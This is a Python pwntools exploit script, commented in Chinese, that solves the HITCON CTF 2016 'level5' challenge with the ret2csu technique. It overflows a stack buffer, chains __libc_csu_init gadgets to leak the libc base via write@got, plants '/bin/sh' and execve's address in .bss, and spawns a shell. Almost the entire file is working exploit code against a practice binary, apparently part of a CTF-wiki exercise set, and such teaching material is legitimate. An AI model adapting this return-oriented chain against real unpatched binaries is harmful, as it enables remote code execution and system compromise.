#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""HITCON CTF 2016 level5（CTF-wiki ret2__libc_csu_init 中级题）。

vulnerable_function 用 read(0, buf, 512) 读入 rbp-0x80，溢出覆盖返回地址。
程序是 64 位非 PIE，没有 system，只能借助 __libc_csu_init 的通用 gadget：
  0x40061a: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
  0x400600: mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12+rbx*8]

利用链：
  1. write(1, write@got, 8) 泄露 libc 基址，返回 main
  2. read(0, bss, 16) 向 bss 写入 "/bin/sh\\0" + execve 地址，返回 main
  3. call [bss+8] => execve(bss, NULL, NULL)
"""
import os
import sys
import time

from pwn import ELF, context, log, p64, u64

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "..", "common"))
from exp_common import start, verify_shell, x64_libc  # noqa: E402

CSU_END = 0x40061A     # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_FRONT = 0x400600   # mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12+rbx*8]
OFFSET = 0x80 + 8      # buf(rbp-0x80) + saved rbp
BSS = 0x601540         # .bss 之后未用的可写页


def csu(rbx, rbp, r12, r13, r14, r15, ret):
    payload = b"A" * OFFSET
    payload += p64(CSU_END)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(CSU_FRONT)
    payload += b"B" * 0x38      # add rsp,8 + 6 次 pop 填补
    payload += p64(ret)
    return payload


def main():
    context.clear(arch="amd64", os="linux")
    context.log_level = "info"
    elf = ELF("./bin/level5", checksec=False)
    libc = ELF(x64_libc(), checksec=False)
    write_got = elf.got["write"]
    read_got = elf.got["read"]
    main_addr = elf.symbols["main"]
    log.info("write@got=%#x read@got=%#x main=%#x bss=%#x",
             write_got, read_got, main_addr, BSS)

    p = start("ctfwiki_ret2csu", "level5", arch="amd64")

    # 阶段一：write(1, write@got, 8)
    p.recvuntil(b"Hello, World\n")
    p.send(csu(0, 1, write_got, 8, write_got, 1, main_addr))
    leak = p.recvn(8, timeout=5)
    assert len(leak) == 8, "泄露不完整: %r" % leak
    write_addr = u64(leak)
    libc_base = write_addr - libc.symbols["write"]
    execve_addr = libc_base + libc.symbols["execve"]
    log.info("write=%#x libc_base=%#x execve=%#x",
             write_addr, libc_base, execve_addr)

    # 阶段二：read(0, bss, 16)，写入 "/bin/sh" 与 execve 地址
    p.recvuntil(b"Hello, World\n")
    p.send(csu(0, 1, read_got, 16, BSS, 0, main_addr))
    time.sleep(0.3)   # 等 chained read 进入阻塞，避免与下一次 read 合并
    p.send(b"/bin/sh\x00" + p64(execve_addr))

    # 阶段三：call [bss+8] => execve(bss, NULL, NULL)
    p.recvuntil(b"Hello, World\n")
    p.send(csu(0, 1, BSS + 8, 0, 0, BSS, 0))

    ok = verify_shell(p, "PWNED_ret2csu")
    log.success("ret2csu %s", "成功" if ok else "失败")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
